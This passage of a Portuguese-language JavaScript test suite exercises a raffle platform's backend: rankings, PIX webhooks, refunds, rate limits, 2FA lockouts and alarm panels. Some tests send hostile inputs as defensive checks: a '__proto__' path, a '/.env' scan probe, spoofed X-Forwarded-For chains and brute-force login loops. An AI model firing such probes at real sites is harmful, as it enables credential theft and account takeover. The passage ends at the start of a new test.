        ok(saved.status === 200 && saved.data.data.topBuyerPrizes.join() === '500,200.5,100', `${saved.status} ${JSON.stringify(saved.data)}`);
        await call('PATCH', `/api/raffles/${id}/toggle`, { token: panelToken });
        const empty = await ranking();
        ok(empty.status === 200 && empty.data.data.positions.length === 3 && empty.data.data.positions.every((p) => p.name === null), JSON.stringify(empty.data));

        const people = {};
        for (const [key, name] of [['a', 'Alice Andrade'], ['b', 'Bento Barros'], ['c', 'Celia Campos'], ['d', 'Dario Dias'], ['e', 'Edson Egito']]) {
            people[key] = await User.create({ name, email: `rank-${key}@exemplo.com`, phone: `2197766${String(key.charCodeAt(0)).padStart(4, '0')}`, password: 'SenhaForte77!Rk' });
        }
        let next = 1;
        const buy = async (key, quantity, minutesAgo, status = 'sold') => {
            const numbers = Array.from({ length: quantity }, () => String(next++).padStart(3, '0'));
            const at = new Date(Date.now() - minutesAgo * 60000);
            const { insertedId } = await Order.collection.insertOne({
                userId: people[key]._id, raffleId: raffleOid, quantity, unitPrice: 1, amount: quantity, numbers,
                status: status === 'sold' ? 'paid' : 'pending', transactionId: `tx_rk_${key}_${next}`,
                expiresAt: new Date(Date.now() + 600000), createdAt: at, paidAt: status === 'sold' ? at : null, updatedAt: at, shortfall: 0,
            });
            await Quota.updateMany({ raffleId: raffleOid, number: { $in: numbers } }, { $set: { status, ownerId: people[key]._id, orderId: insertedId } });
            return insertedId;
        };
        const podium = (res) => res.data.data.positions.map((p) => `${p.name}:${p.quotas}`).join(' | ');

        await buy('a', 30, 50);
        await buy('c', 20, 30); // empata com Bento, mas chegou depois
        await buy('b', 20, 40);
        await buy('d', 10, 20);
        await buy('e', 50, 10, 'reserved'); // PIX não pago não conta
        const first = await ranking();
        ok(podium(first) === 'Alice A.:30 | Bento B.:20 | Celia C.:20', podium(first));
        const text = JSON.stringify(first.data);
        ok(!/@|rank-|2197766|Andrade/.test(text) && !text.includes(String(people.a._id)), `vazou dado pessoal: ${text}`);

        const overtake = await buy('d', 30, 1); // Dario vai de 10 para 40 e passa todo mundo
        const second = await ranking();
        ok(podium(second) === 'Dario D.:40 | Alice A.:30 | Bento B.:20', podium(second));

        // Painel: os mesmos lugares, com contato completo; cliente não acessa
        const buyers = await call('GET', `${url}/buyers`, { token: panelToken });
        ok(buyers.data.data.topBuyers[0].email === 'rank-d@exemplo.com' && buyers.data.data.topBuyers[0].prize === 500, JSON.stringify(buyers.data.data.topBuyers));
        ok((await call('GET', `${url}/buyers`, { token: customerToken })).status === 403, 'cliente viu os compradores');

        // Estorno: as cotas voltam ao estoque e a posição cai sozinha
        await Order.collection.updateOne({ _id: overtake }, { $set: { status: 'refunded' } });
        await Quota.updateMany({ orderId: overtake }, { $set: { status: 'available' }, $unset: { ownerId: 1, orderId: 1 } });
        const third = await ranking();
        ok(podium(third) === 'Alice A.:30 | Bento B.:20 | Celia C.:20', podium(third));

        // Mudar prêmio com vendas gera alarme (alto se diminuiu); encerradas as vendas, trava
        const up = await edit([600, 200.5, 100]);
        ok(up.status === 200, `aumentar: ${up.status}`);
        ok((await alertOf('rifa_premio_ranking_alterado')).severity === 'medio', 'aumento não gerou alarme médio');
        await SecurityAlert.deleteMany({ type: 'rifa_premio_ranking_alterado' });
        const down = await edit([600, 200.5]);
        ok(down.status === 200, `retirar 3º: ${down.status}`);
        ok((await alertOf('rifa_premio_ranking_alterado')).severity === 'alto', 'retirar prêmio não gerou alarme alto');
        await call('PATCH', `/api/raffles/${id}/toggle`, { token: panelToken });
        ok((await edit([1])).status === 409, 'mudou o prêmio com as vendas encerradas');
        ok((await Raffle.findById(id)).topBuyerPrizes.join() === '600,200.5', 'prêmio gravado mesmo bloqueado');
        const closed = await ranking();
        ok(closed.data.data.final === true && podium(closed) === 'Alice A.:30 | Bento B.:20', JSON.stringify(closed.data));

        await Promise.all([
            Quota.deleteMany({ raffleId: raffleOid }), Order.deleteMany({ raffleId: raffleOid }), Raffle.deleteOne({ _id: id }),
            User.deleteMany({ email: /^rank-/ }),
        ]);
    });
    await test('Reservou, vendas fecharam, pagou DEPOIS → não recebe número (reembolso)', async () => {
        const o = await call('POST', '/api/payment/create-order', { token: customerToken, body: { raffleId, quantity: 10 } });
        ok(o.status === 200, `pedido: ${o.status} ${JSON.stringify(o.data)}`);
        const close = await call('PATCH', `/api/raffles/${raffleId}/toggle`, { token: panelToken });
        ok(close.status === 200 && /1 PIX/.test(close.data.message), `fechar: ${close.status} ${JSON.stringify(close.data)}`);
        const order = await Order.findById(o.data.orderId);
        ok(order.status === 'cancelled', `pedido ficou ${order.status}`);
        const { raw, sig } = signWebhook({ event: 'order.approved', order: { transaction_code: o.data.transactionId, status: 'approved', amount: '10.00' } });
        const w = await call('POST', '/api/payment/webhook', { raw, headers: { 'X-Webhook-Signature': sig } });
        ok(w.status === 200, `webhook: ${w.status} ${JSON.stringify(w.data)}`);
        const paid = await Order.findById(o.data.orderId);
        const sold = await Quota.countDocuments({ raffleId, status: 'sold' });
        ok(paid.status === 'paid' && paid.shortfall === 10 && sold === 0, `status ${paid.status} falta ${paid.shortfall} vendidas ${sold}`);
    });
    await test('Horário do sorteio passou e a rifa segue vendendo até o admin desativar', async () => {
        const re = await call('PATCH', `/api/raffles/${raffleId}/toggle`, { token: panelToken });
        ok(re.status === 200, `reativar: ${re.status} ${JSON.stringify(re.data)}`);
        await Raffle.updateOne({ _id: raffleId }, { $set: { drawDate: new Date(Date.now() - 60000) } });
        await new Promise((r2) => setTimeout(r2, 50));
        const o = await call('POST', '/api/payment/create-order', { token: customerToken, body: { raffleId, quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        const r = await Raffle.findById(raffleId);
        ok(r.status === 'active' && r.isActive, `rifa ficou ${r.status}/${r.isActive}`);
    });
    await test('Quantidade fora das opções (3 cotas, alterada por fora do site) → 400 e alarme', async () => {
        const ip = newIp();
        const before = await Order.countDocuments({ raffleId });
        const o = await call('POST', '/api/payment/create-order', { ip, token: customerToken, body: { raffleId, quantity: 3 } });
        ok(o.status === 400 && /10 em 10/.test(o.data.message), `${o.status} ${JSON.stringify(o.data)}`);
        ok(await Order.countDocuments({ raffleId }) === before, 'criou pedido com quantidade proibida');
        await alertOf('quantidade_fora_das_opcoes', { ip });
    });
    await test('Máximo por pedido que não é múltiplo de 10 (sobra) continua permitido', async () => {
        const { isOfferedQuantity, maxPerOrder } = require('../services/orderLimits');
        const raffle = { totalQuotas: 55, quickSelectPackages: [10, 25] };
        ok(isOfferedQuantity(raffle, 25, 40), 'pacote 25');
        ok(isOfferedQuantity(raffle, maxPerOrder(55), 40), `máximo por pedido ${maxPerOrder(55)}`);
        ok(isOfferedQuantity(raffle, 7, 7), 'últimas 7 cotas');
        ok(!isOfferedQuantity(raffle, 7, 40), '7 avulsas');
    });
    await test('Admin desativa e lança o vencedor quando quiser (sem trava de horário)', async () => {
        await Raffle.updateOne({ _id: raffleId }, { $set: { drawDate: new Date(Date.now() + 3600000) } }); // sorteio ainda no futuro
        const close = await call('PATCH', `/api/raffles/${raffleId}/toggle`, { token: panelToken });
        ok(close.status === 200, `desativar: ${close.status}`);
        const r = await call('GET', `/api/admin/raffle/${raffleId}/draw?number=1`, { token: panelToken });
        ok(r.status === 200 && !/horário/.test(r.data.data.reason || ''), `${r.status} ${JSON.stringify(r.data)}`);
    });
    await test('Só vale número PAGO antes do fechamento: pago depois não pode ganhar', async () => {
        const closedAt = new Date(Date.now() - 2 * 3600000);
        const r = await Raffle.create({ title: 'Rifa Elegibilidade', pricePerQuota: 1, totalQuotas: 10, availableQuotas: 10, isActive: false, status: 'inactive', federalContest: '6100', drawDate: new Date(Date.now() - 3600000), salesClosedAt: closedAt });
        await Quota.insertMany(Array.from({ length: 10 }, (_, i) => ({ raffleId: r._id, number: String(i + 1).padStart(2, '0'), status: 'available' })));
        const mk = async (num, createdAt, paidAt) => {
            const { insertedId } = await Order.collection.insertOne({ userId: customer._id, raffleId: r._id, quantity: 1, unitPrice: 1, amount: 1, numbers: [num], status: 'paid', transactionId: `tx_el_${num}`, expiresAt: new Date(), createdAt, paidAt, updatedAt: paidAt, shortfall: 0 });
            await Quota.updateOne({ raffleId: r._id, number: num }, { $set: { status: 'sold', ownerId: customer._id, orderId: insertedId } });
        };
        await mk('01', new Date(closedAt - 30 * 60000), new Date(closedAt - 20 * 60000)); // pago antes
        await mk('02', new Date(closedAt - 10 * 60000), new Date(closedAt.getTime() + 5 * 60000)); // reservou antes, pagou DEPOIS
        const p1 = await call('GET', `/api/admin/raffle/${r._id}/draw?number=01`, { token: panelToken });
        const p2 = await call('GET', `/api/admin/raffle/${r._id}/draw?number=02`, { token: panelToken });
        ok(p1.data.data.canConfirm === true, `01: ${JSON.stringify(p1.data)}`);
        ok(p2.data.data.canConfirm === false && /pago depois/.test(p2.data.data.reason), `02: ${JSON.stringify(p2.data)}`);
        const bad = await call('POST', `/api/admin/raffle/${r._id}/draw`, { token: panelToken, body: { winningNumber: '02', drawReference: 'Loteria Federal, concurso 6100' } });
        ok(bad.status === 409, `confirmar 02: ${bad.status} ${JSON.stringify(bad.data)}`);
        const good = await call('POST', `/api/admin/raffle/${r._id}/draw`, { token: panelToken, body: { winningNumber: '01', drawReference: 'Loteria Federal, concurso 6100' } });
        ok(good.status === 200, `confirmar 01: ${good.status} ${JSON.stringify(good.data)}`);
    });

    console.log('\n== 10. Força bruta, exportação e painel de alarmes ==');
    await clearLimits();
    await test('9 senhas erradas na mesma conta e IP → 429 e alarme "forca_bruta"', async () => {
        const ip = newIp();
        let last;
        for (let i = 0; i < 9; i += 1) last = await call('POST', '/api/auth/login', { ip, body: { email: 'alguem@exemplo.com', password: `chute${i}` } });
        ok(last.status === 429, `status ${last.status}`);
        await alertOf('forca_bruta', { ip });
    });
    await test('15 senhas erradas de IPs diferentes (botnet) → conta bloqueada e alarme', async () => {
        for (let i = 0; i < 15; i += 1) await call('POST', '/api/auth/login', { body: { email: 'vitima@exemplo.com', password: `chute${i}` } });
        await alertOf('conta_bloqueada', { email: 'vitima@exemplo.com' });
    });
    await test('Exportar a lista inteira de clientes → alarme "exportacao_clientes"', async () => {
        const r = await call('GET', '/api/customers?limit=1000&page=1', { token: panelToken });
        ok(r.status === 200, `status ${r.status}`);
        await alertOf('exportacao_clientes');
    });
    await test('Logo com tipo "__proto__" → 400 (sem mexer no protótipo)', async () => {
        const r = await call('POST', '/api/admin/settings/__proto__', { token: panelToken, body: {} });
        ok(r.status === 400, `${r.status} ${JSON.stringify(r.data)}`);
    });
    await test('Painel lista os alarmes com contagem e IP de quem olha; cliente não vê', async () => {
        const r = await call('GET', '/api/admin/security/alerts', { token: panelToken, ip: '203.0.113.77' });
        ok(r.status === 200 && r.data.data.length > 0, `${r.status}`);
        ok(r.data.viewerIp === '203.0.113.77', `viewerIp ${r.data.viewerIp}`);
        const total = Object.values(r.data.counts).reduce((s, n) => s + n, 0);
        ok(total > 0, 'contagem zerada');
        ok((await call('GET', '/api/admin/security/alerts', { token: customerToken })).status === 403, 'cliente viu os alarmes');
    });
    await test('IP real atrás das máquinas internas do Render (e sem dar para falsificar)', async () => {
        const real = await call('GET', '/api/admin/security/alerts', { token: panelToken, ip: '203.0.113.9, 10.28.153.94, 10.24.43.27' });
        ok(real.data.viewerIp === '203.0.113.9', `viu ${real.data.viewerIp}`);
        const spoof = await call('GET', '/api/admin/security/alerts', { token: panelToken, ip: '6.6.6.6, 10.0.0.1, 203.0.113.9, 10.24.43.27' });
        ok(spoof.data.viewerIp === '203.0.113.9', `falsificação passou: ${spoof.data.viewerIp}`);
    });
    await test('IP real atrás da Cloudflare + Render (caminho de produção), sem dar para falsificar', async () => {
        const seen = async (ip) => (await call('GET', '/api/admin/security/alerts', { token: panelToken, ip })).data.viewerIp;
        const cases = {
            '203.0.113.9, 172.71.151.221, 10.28.153.94': '203.0.113.9',
            '2804:14c:1:2:3:4:5:6, 104.22.17.17, 10.31.49.132': '2804:14c:1:2:3:4:5:6',
            '203.0.113.9, 2606:4700::6810:1, 10.31.49.132': '203.0.113.9',
            '6.6.6.6, 203.0.113.9, 172.71.151.221, 10.28.153.94': '203.0.113.9',
            '6.6.6.6, 172.71.151.1, 203.0.113.9, 172.71.151.221, 10.28.153.94': '203.0.113.9',
            '6.6.6.6, 172.71.0.5, 172.71.151.221, 10.28.153.94': '172.71.0.5',
            'qualquer-coisa, 172.71.151.221, 10.28.153.94': '172.71.151.221',
        };
        for (const [chain, expected] of Object.entries(cases)) ok(await seen(chain) === expected, `"${chain}" → ${await seen(chain)} (esperado ${expected})`);
    });
    await test('IPv6: trocar de endereço dentro da mesma rede não zera o limite de tentativas', async () => {
        let last;
        for (let i = 1; i <= 9; i += 1) last = await call('POST', '/api/auth/login', { ip: `2804:14c:aa:bb::${i}, 172.71.151.221, 10.28.1.1`, body: { email: 'ipv6@exemplo.com', password: `chute${i}` } });
        ok(last.status === 429, `9ª tentativa: ${last.status}`);
        const other = await call('POST', '/api/auth/login', { ip: '2804:14c:aa:cc::1, 172.71.151.221, 10.28.1.1', body: { email: 'ipv6@exemplo.com', password: 'chute' } });
        ok(other.status === 401, `outra rede foi bloqueada junto: ${other.status}`);
    });
    await test('Log: conferência de saúde ok não aparece; o resto continua aparecendo', async () => {
        const lines = []; const original = console.log;
        console.log = (...args) => { lines.push(args.join(' ')); };
        try { await call('GET', '/api/health'); await call('GET', '/api/settings'); await sleep(50); } finally { console.log = original; }
        ok(!lines.some((l) => l.includes('/api/health')) && lines.some((l) => l.includes('/api/settings')), lines.join(' | '));
    });
    await sleep(600);
    await test('"Marcar todos como vistos" zera os não vistos (histórico continua)', async () => {
        const ack = await call('POST', '/api/admin/security/alerts/ack', { token: panelToken, body: { all: true } });
        ok(ack.status === 200, `${ack.status} ${JSON.stringify(ack.data)}`);
        const r = await call('GET', '/api/admin/security/alerts', { token: panelToken });
        const total = Object.values(r.data.counts).reduce((s, n) => s + n, 0);
        ok(total === 0, `ainda há ${total} não vistos: ${JSON.stringify(r.data.counts)}`);
        const hist = await call('GET', '/api/admin/security/alerts?status=todos', { token: panelToken });
        ok(hist.data.data.length > 0, 'histórico vazio');
    });

    console.log('\n== 10b. Ataques lentos (limites de 24 h) ==');
    await test('Recuperação: no máximo 5 códigos por conta por dia; o 6º pedido é ignorado e vira alarme', async () => {
        const bob = await User.findOne({ email: 'bob.silva@exemplo.com' });
        let lastHash = null;
        for (let i = 1; i <= 6; i += 1) {
            await User.updateOne({ _id: bob._id }, { $set: { resetCodeSentAt: null } }); // pula a espera de 60 s
            const r = await call('POST', '/api/auth/recovery/request', { body: { email: bob.email, channel: 'email' } });
            ok(r.status === 200, `pedido ${i}: ${r.status}`);
            const u = await User.findById(bob._id).select('+resetCodeHash');
            if (i <= 5) {
                ok(u.resetCodeHash && u.resetCodeHash !== lastHash, `pedido ${i} não gerou código novo`);
                lastHash = u.resetCodeHash;
            } else {
                ok(u.resetCodeHash === lastHash, 'o 6º pedido gerou código novo');
            }
        }
        await alertOf('recuperacao_abuso', { userId: bob._id });
    });
    await test('2FA: 10 erros em 30 min bloqueiam; e 20 em 24 h bloqueiam mesmo depois da janela curta', async () => {
        const { twoFactorLock } = need('middleware/security');
        const email = 'lento@exemplo.com';
        for (let i = 0; i < 10; i += 1) await twoFactorLock.fail(email);
        ok((await twoFactorLock.remaining(email)) > 0, 'não bloqueou com 10');
        const shortId = crypto.createHash('sha256').update(`bloqueio-2fa|${email}`).digest('hex');
        await RateLimit.deleteOne({ _id: shortId }); // simula: passaram os 30 min
        ok((await twoFactorLock.remaining(email)) === 0, 'continuou bloqueado sem motivo');
        for (let i = 0; i < 10; i += 1) await twoFactorLock.fail(email);
        await RateLimit.deleteOne({ _id: shortId }); // passaram mais 30 min
        const left = await twoFactorLock.remaining(email);
        ok(left > 3600, `bloqueio de 24 h não segurou (restam ${left} s)`);
    });
    await test('Admin com 2FA bloqueado no dia: nem o código CERTO passa (429)', async () => {
        const { twoFactorLock } = need('middleware/security');
        for (let i = 0; i < 20; i += 1) await twoFactorLock.fail(admin.email);
        const shortId = crypto.createHash('sha256').update(`bloqueio-2fa|${admin.email}`).digest('hex');
        await RateLimit.deleteOne({ _id: shortId });
        const r = await call('POST', '/api/auth/login', { body: { email: admin.email, password: adminPw, panel: 'admin', code: await code() } });
        ok(r.status === 429 && /hora/.test(r.data.message), `${r.status} ${JSON.stringify(r.data)}`);
    });
    await test('Emergência: "npm run create-admin" troca a senha, destrava a conta e avisa no painel', async () => {
        const newPw = 'SenhaDoTerminal2026Z';
        const run = spawnSync(process.execPath, [path.join(BACKEND, 'createAdmin.js'), admin.email], {
            cwd: SCRATCH, encoding: 'utf8', timeout: 60000, env: { ...process.env, ADMIN_PASSWORD: newPw },
        });
        ok(run.status === 0, `saída ${run.status}: ${run.stderr || run.stdout}`);
        const r = await call('POST', '/api/auth/login', { body: { email: admin.email, password: newPw, panel: 'admin', code: await code() } });
        ok(r.status === 200 && r.data.data && r.data.data.token, `login depois de destravar: ${r.status} ${JSON.stringify(r.data)}`);
        await alertOf('senha_admin_alterada', { ip: 'terminal' });
    });

    console.log('\n== 12. Fluxo completo do negócio (do cadastro ao ganhador) ==');
    await clearLimits();
    panelToken = await panelLogin('SenhaDoTerminal2026Z');
    let flow = {};
    await test('Admin cria e ativa a rifa; ela aparece no site', async () => {
        const r = await createRaffleApi(3 * 86400000, 100);
        ok(r.status === 201, `${r.status} ${JSON.stringify(r.data)}`);
        flow.raffleId = r.data.data.id;
        ok((await call('PATCH', `/api/raffles/${flow.raffleId}/toggle`, { token: panelToken })).status === 200, 'ativar');
        const list = await call('GET', '/api/raffles');
        ok(list.data.data.some((x) => x.id === flow.raffleId), 'rifa não aparece no site');
    });
    await test('Admin edita o nome da rifa (com a rifa no ar)', async () => {
        const fd = new FormData();
        fd.append('title', 'Rifa Oficial de Teste');
        const res = await fetch(`${BASE}/api/admin/raffle/${flow.raffleId}`, { method: 'PATCH', headers: { Authorization: `Bearer ${panelToken}`, 'X-Forwarded-For': newIp() }, body: fd });
        const data = await res.json();
        ok(res.status === 200 && data.data.title === 'Rifa Oficial de Teste', `${res.status} ${JSON.stringify(data)}`);
    });
    await test('Cliente novo se cadastra, compra um pacote e recebe o PIX', async () => {
        const reg = await call('POST', '/api/auth/register', { body: { name: 'Carla Mendes', email: 'carla.mendes@exemplo.com', phone: '21988776655', cpf: makeCpf(918273645), password: 'CarlaSenha2026!' } });
        ok(reg.status === 201, `cadastro ${reg.status} ${JSON.stringify(reg.data)}`);
        flow.token = reg.data.data.token;
        const o = await call('POST', '/api/payment/create-order', { token: flow.token, body: { raffleId: flow.raffleId, quantity: 10 } });
        ok(o.status === 200 && o.data.pixCopyPaste && o.data.reservedQuotaNumbers.length === 10, `pedido ${o.status} ${JSON.stringify(o.data)}`);
        flow.order = o.data;
    });
    await test('PIX pago (webhook) → 10 números confirmados em "Meus números" e no site', async () => {
        const { raw, sig } = signWebhook({ event: 'order.approved', order: { transaction_code: flow.order.transactionId, status: 'approved', amount: '10.00' } });
        const w = await call('POST', '/api/payment/webhook', { raw, headers: { 'X-Webhook-Signature': sig } });
        ok(w.status === 200, `webhook ${w.status} ${JSON.stringify(w.data)}`);
        const again = await call('POST', '/api/payment/webhook', { raw, headers: { 'X-Webhook-Signature': sig } });
        ok(again.status === 200 && /anteriormente/.test(again.data.message), 'webhook repetido entregou de novo');
        const mine = await call('GET', '/api/auth/my-numbers', { token: flow.token });
        const group = mine.data.find((g) => g.id === flow.raffleId);
        ok(group && group.numbers.length === 10 && group.pendingNumbers.length === 0, JSON.stringify(mine.data));
        flow.numbers = group.numbers;
        const st = await call('GET', `/api/payment/orders/${flow.order.orderId}`, { token: flow.token });
        ok(st.data.data.status === 'paid', `pedido ${st.data.data.status}`);
        await sleep(3100); // a lista pública guarda a contagem por 3 s
        const pub = await call('GET', `/api/raffles/${flow.raffleId}`);
        ok(pub.data.data.soldQuotas === 10, `vendidas no site: ${pub.data.data.soldQuotas}`);
    });
    await test('Sino do painel mostra a venda e leva para a página certa', async () => {
        const n = await call('GET', '/api/admin/notifications', { token: panelToken });
        const sale = n.data.data.find((x) => x.type === 'venda');
        ok(sale && sale.page === 'rifas', JSON.stringify(n.data.data.slice(0, 3)));
    });
    await test('Atendimento: cliente pergunta, equipe responde, cliente vê a resposta', async () => {
        const t = await call('POST', '/api/support', { token: flow.token, body: { name: 'Carla Mendes', email: 'carla.mendes@exemplo.com', subject: 'numeros', message: 'Quero conferir se os meus números foram confirmados, obrigada.' } });
        ok(t.status === 201, `${t.status} ${JSON.stringify(t.data)}`);
        const list = await call('GET', '/api/admin/support?status=aberto', { token: panelToken });
        const ticket = list.data.data.find((x) => x.protocol === t.data.data.protocol);
        ok(ticket, 'atendimento não apareceu no painel');
        const rep = await call('POST', `/api/admin/support/${ticket.id}/reply`, { token: panelToken, body: { text: 'Confirmados! Boa sorte.', close: true } });
        ok(rep.status === 200, `resposta ${rep.status}`);
        const mine = await call('GET', '/api/support/mine', { token: flow.token });
        ok(mine.data.data[0].messages.some((m) => m.from === 'equipe'), 'cliente não vê a resposta');
    });
    await test('Admin encerra as vendas, confere o número e lança o ganhador; resultado público', async () => {
        ok((await call('PATCH', `/api/raffles/${flow.raffleId}/toggle`, { token: panelToken })).status === 200, 'desativar');
        const n = flow.numbers[3];
        const pv = await call('GET', `/api/admin/raffle/${flow.raffleId}/draw?number=${n}`, { token: panelToken });
        ok(pv.data.data.canConfirm === true, JSON.stringify(pv.data));
        const cf = await call('POST', `/api/admin/raffle/${flow.raffleId}/draw`, { token: panelToken, body: { winningNumber: n, drawReference: 'Loteria Federal, concurso 6123, 1º prêmio' } });
        ok(cf.status === 200 && /Carla/.test(cf.data.message), `${cf.status} ${JSON.stringify(cf.data)}`);
        const res = await call('GET', '/api/raffles/results');
        const win = res.data.data.find((x) => x.id === flow.raffleId);
        ok(win && win.winnerName === 'Carla M.' && win.winningNumber === n, JSON.stringify(win));
        const mine = await call('GET', '/api/auth/my-numbers', { token: flow.token });
        ok(mine.data.find((g) => g.id === flow.raffleId).winningNumber === n, 'cliente não vê que ganhou');
    });
    await test('Senha errada ao desativar o 2FA: 400 (antes era 401 e desconectava o admin)', async () => {
        const r = await call('POST', '/api/admin/2fa/disable', { token: panelToken, body: { password: 'senha-errada', code: '000000' } });
        ok(r.status === 400, `status ${r.status}`);
        ok((await call('GET', '/api/admin/stats', { token: panelToken })).status === 200, 'sessão caiu');
    });

    console.log('\n== 10b. Muita gente ao mesmo tempo (o servidor não pode travar) ==');
    await clearLimits();
    const { pickRandomAvailable } = need('services/randomQuotas');
    const pw = need('utils/passwordHash');
    await test('15 cadastros no MESMO instante → todos entram, cada um com seu número (antes: "Registro duplicado")', async () => {
        const people = Array.from({ length: 15 }, (_, i) => ({ name: 'Cliente Junto', email: `junto${i}@exemplo.com`, phone: `2197766${String(i).padStart(4, '0')}`, cpf: makeCpf(880000 + i), password: `Girassol${i}Azul!9` }));
        const res = await Promise.all(people.map((body) => call('POST', '/api/auth/register', { body })));
        ok(res.every((r) => r.status === 201), res.filter((r) => r.status !== 201).map((r) => `${r.status} ${r.data && r.data.message}`).join(' | '));
        const docs = await User.find({ email: /^junto\d+@/ }).select('+password');
        ok(new Set(docs.map((d) => d.sequentialId)).size === 15, 'número de cliente repetido');
        ok(docs.every((d) => /^\$2[aby]\$12\$/.test(d.password)), 'senha gravada sem o embaralhamento de custo 12');
        const login = await call('POST', '/api/auth/login', { body: { email: people[3].email, password: people[3].password } });
        ok(login.status === 200, `login depois do cadastro: ${login.status} ${JSON.stringify(login.data)}`);
    });
    await test('Fila de senhas cheia → "aguarde alguns segundos" (503) e alarme; o resto do site responde na hora', async () => {
        const hash = require('bcryptjs').hashSync('certa', 11);
        const all = Array.from({ length: pw.MAX_WAITING + 20 }, () => pw.comparePassword('errada', hash).then(() => 'ok', (e) => e.status));
        const login = await call('POST', '/api/auth/login', { body: { email: 'junto1@exemplo.com', password: 'Girassol1Azul!9' } });
        const t = Date.now();
        const list = await call('GET', '/api/raffles');
        const took = Date.now() - t;
        ok(login.status === 503 && /Aguarde/.test(login.data.message), `login com a fila cheia: ${login.status} ${JSON.stringify(login.data)}`);
        ok(list.status === 200 && took < 2000, `lista levou ${took} ms`);
        const results = await Promise.all(all);
        ok(results.filter((r) => r === 503).length >= 15 && results.filter((r) => r === 'ok').length >= pw.MAX_WAITING, `recusados ${results.filter((r) => r === 503).length}`);
        await alertOf('servidor_sobrecarregado');
        ok((await call('POST', '/api/auth/login', { body: { email: 'junto1@exemplo.com', password: 'Girassol1Azul!9' } })).status === 200, 'não voltou ao normal depois da fila');
    });
    await test('Sorteio dos números da compra: só livres, sem repetir, sem favorecer números baixos, e pega até o último', async () => {
        const raffle = { _id: new mongoose.Types.ObjectId(), totalQuotas: 4000 };
        await Quota.insertMany(Array.from({ length: 4000 }, (_, i) => ({ raffleId: raffle._id, number: String(i + 1).padStart(4, '0'), status: 'available' })));
        let low = 0;
        for (let i = 0; i < 300; i += 1) {
            const got = await pickRandomAvailable(raffle, 10, null);
            ok(got.length === 10 && new Set(got.map((q) => q.number)).size === 10, `rodada ${i}: ${got.length}`);
            low += got.filter((q) => Number(q.number) <= 2000).length;
        }
        ok(low > 1350 && low < 1650, `metade baixa saiu ${low} de 3000 (esperado perto de 1500)`);
        // Quase esgotada: sobram 15 espalhadas
        const keep = (await pickRandomAvailable(raffle, 15, null)).map((q) => q._id);
        await Quota.updateMany({ raffleId: raffle._id, _id: { $nin: keep } }, { $set: { status: 'sold' } });
        const last = await pickRandomAvailable(raffle, 10, null);
        ok(last.length === 10 && last.every((q) => keep.some((id) => String(id) === String(q._id))), `quase esgotada: ${last.length}`);
        ok((await pickRandomAvailable(raffle, 40, null)).length === 15, 'pediu mais do que existe');
        // Rifa antiga, com números em outro formato
        await Quota.deleteMany({ raffleId: raffle._id });
        await Quota.insertMany(Array.from({ length: 50 }, (_, i) => ({ raffleId: raffle._id, number: String(i + 1), status: 'available' })));
        ok((await pickRandomAvailable(raffle, 10, null)).length === 10, 'formato antigo');
        await Quota.deleteMany({ raffleId: raffle._id });
    });
    await test('40 visitantes abrindo a lista juntos → o banco conta as cotas uma vez só', async () => {
        await sleep(3100);
        const original = Quota.aggregate;
        let counts = 0;
        Quota.aggregate = function aggregate(...args) { counts += 1; return original.apply(this, args); };
        try {
            const res = await Promise.all(Array.from({ length: 40 }, () => call('GET', '/api/raffles')));
            ok(res.every((r) => r.status === 200) && counts <= 2, `${counts} contagens no banco`);
        } finally {
            Quota.aggregate = original;
        }
    });

    await test('Painel aberto: alarmes e sino só mandam a lista de novo quando algo muda', async () => {
        await clearLimits();
        // O próprio login gera um alarme (IP novo): espera gravar, senão a lista muda no meio
        const loginIp = newIp();
        const token = await panelLogin('SenhaDoTerminal2026Z', loginIp);
        await alertOf('novo_ip_admin', { ip: loginIp });
        for (const url of ['/api/admin/security/alerts?status=abertos&page=1', '/api/admin/notifications?x=1']) {
            const full = await call('GET', url, { token });
            ok(full.status === 200 && Array.isArray(full.data.data) && full.data.version, `${url}: ${JSON.stringify(full.data).slice(0, 150)}`);
            const same = await call('GET', `${url}&v=${full.data.version}`, { token });
            ok(same.data.unchanged === true && same.data.data === undefined && JSON.stringify(same.data).length < 100, `${url} repetiu a lista`);
        }
        const before = await call('GET', '/api/admin/security/alerts?status=abertos&page=1', { token });
        const ip = newIp();
        await call('GET', '/.env', { ip });
        await alertOf('varredura', { ip });
        const after = await call('GET', `/api/admin/security/alerts?status=abertos&page=1&v=${before.data.version}`, { token });
        ok(!after.data.unchanged && after.data.data.some((a) => a.ip === ip), 'ataque novo não apareceu na consulta seguinte');
    });
    await test('Tela do PIX: consulta curta enquanto espera; completa quando muda', async () => {
        await clearLimits();
        const r = await Raffle.create({ title: 'Rifa Resumo', pricePerQuota: 1, totalQuotas: 100, availableQuotas: 100, isActive: true, status: 'active', federalContest: '6140', drawDate: new Date(Date.now() + 86400000) });
        await Quota.insertMany(Array.from({ length: 100 }, (_, i) => ({ raffleId: r._id, number: String(i + 1).padStart(3, '0'), status: 'available' })));
        const token = await ppCustomer(40, 'Renata Resumo');
        const o = await call('POST', '/api/payment/create-order', { token, body: { raffleId: String(r._id), quantity: 10 } });
        ok(o.status === 200, `${o.status} ${JSON.stringify(o.data)}`);
        const short = await call('GET', `/api/payment/orders/${o.data.orderId}?resumo=1`, { token });
        ok(short.data.data.status === 'pending' && !short.data.data.numbers && !short.data.data.pixCopyPaste, JSON.stringify(short.data));
        await Order.updateOne({ _id: o.data.orderId }, { $set: { status: 'paid', paidAt: new Date() } });
        const done = await call('GET', `/api/payment/orders/${o.data.orderId}?resumo=1`, { token });
        ok(done.data.data.status === 'paid' && done.data.data.numbers.length === 10, JSON.stringify(done.data));
    });
    await test('Trocar a logo apaga a anterior do banco (não acumula imagem sem uso)', async () => {
        await clearLimits();
        const token = await panelLogin('SenhaDoTerminal2026Z');
        const files = () => mongoose.connection.db.collection('images.files').countDocuments();
        const png = (n) => Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), Buffer.alloc(200, n)]);
        const send = async (n) => {
            const fd = new FormData();
            fd.append('image', new Blob([png(n)], { type: 'image/png' }), 'logo.png');
            const res = await fetch(`${BASE}/api/admin/settings/logo`, { method: 'POST', headers: { Authorization: `Bearer ${token}`, 'X-Forwarded-For': newIp() }, body: fd });
            ok(res.status === 200, `envio da logo: ${res.status} ${await res.text()}`);
        };
        await send(1);
        const first = await files();
        await send(2);
        await send(3);
        ok((await files()) === first, `imagens no banco: ${first} → ${await files()}`);
    });

    console.log('\n== 11. Simulador de PIX ==');
    await test('Simulador recusa ligar com o gateway de verdade configurado', async () => {
